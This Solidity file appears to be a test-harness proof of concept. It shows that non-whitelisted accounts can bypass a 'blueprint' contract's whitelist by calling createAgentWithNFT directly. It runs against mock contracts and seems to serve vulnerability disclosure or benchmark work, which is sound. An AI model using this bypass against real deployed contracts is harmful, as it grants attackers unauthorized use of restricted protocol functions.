// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L06_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal victim = address(0xB0B);
    address internal attacker = address(0xBAD);
    address internal attacker2 = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(victim);

        nft.mint(victim, 1);
        nft.mint(attacker, 2);
        nft.mint(attacker2, 3);

        // Legitimate whitelisted victim creates an agent.
        vm.prank(victim);
        blueprint.createAgentWithWhitelistUsers(
            keccak256("victim-project"), "proposal", address(0), "url", 1
        );

        // Non-whitelisted attacker bypasses the whitelist via createAgentWithNFT.
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");
        _bypassCreate(attacker, keccak256("attacker-project"), 2, "nonWhitelistedCreatesAgent");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "attacker did not create an agent"
        );

        // Repeat with a second non-whitelisted account.
        _bypassCreate(attacker2, keccak256("attacker2-project"), 3, "nonWhitelistedCreatesAgentRepeat");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker2) != bytes32(0),
            "second attacker did not create an agent"
        );
    }

    function _bypassCreate(address who, bytes32 proj, uint256 tokenId, string memory label) private {
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            proj,
            "proposal",
            address(0),
            "url",
            tokenId
        );

        vm.prank(who);
        bool ok = _bypass(label, address(blueprint), data);
        assertTrue(ok, "bypass failed");
    }
}
